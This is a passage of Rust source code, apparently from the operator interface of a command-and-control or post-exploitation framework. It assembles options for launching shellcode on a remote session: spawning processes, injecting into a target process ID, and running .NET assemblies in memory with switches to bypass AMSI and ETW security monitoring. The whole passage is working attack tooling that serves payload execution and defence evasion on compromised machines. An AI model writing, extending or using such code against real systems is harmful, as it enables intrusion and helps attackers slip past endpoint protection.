                        (
                            meta,
                            "shellcode",
                            "run".to_string(),
                            build_shellcode_launch_args(
                                "spawn",
                                "",
                                &path,
                                &spawn_line,
                                0,
                                st.pe_read_wait_ms,
                                false,
                                &opts,
                            ),
                        )
                    }
                }
                "assembly" => {
                    let path = st.assembly_path.trim().to_string();
                    let opts = ShellcodeConvertOptions {
                        input_kind: "dotnet",
                        command_line: &st.assembly_args,
                        is64: st.is64,
                        bypass_amsi: st.bypass_amsi,
                        bypass_etw: st.bypass_etw,
                    };
                    (
                        format!("ExecuteAssembly · {}", file_display_name(&path)),
                        "shellcode",
                        "run".to_string(),
                        build_shellcode_launch_args(
                            "spawn",
                            "",
                            &path,
                            &st.excute_file,
                            0,
                            st.assembly_read_wait_ms,
                            false,
                            &opts,
                        ),
                    )
                }
                _ => {
                    let opts = ShellcodeConvertOptions::default();
                    (
                        format!("shellcode · {}", st.mode),
                        "shellcode",
                        "run".to_string(),
                        build_shellcode_launch_args(
                            &st.mode,
                            &st.payload_text,
                            "",
                            &st.excute_file,
                            st.pid,
                            st.read_wait_ms,
                            st.terminate,
                            &opts,
                        ),
                    )
                }
            };
        match built {
            Ok(args) => {
                st.error = None;
                st.last_meta = Some(meta);
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    module_name,
                    build_module_params(&method_name, args),
                ));
            }
            Err(e) => st.error = Some(e),
        }
    }
}
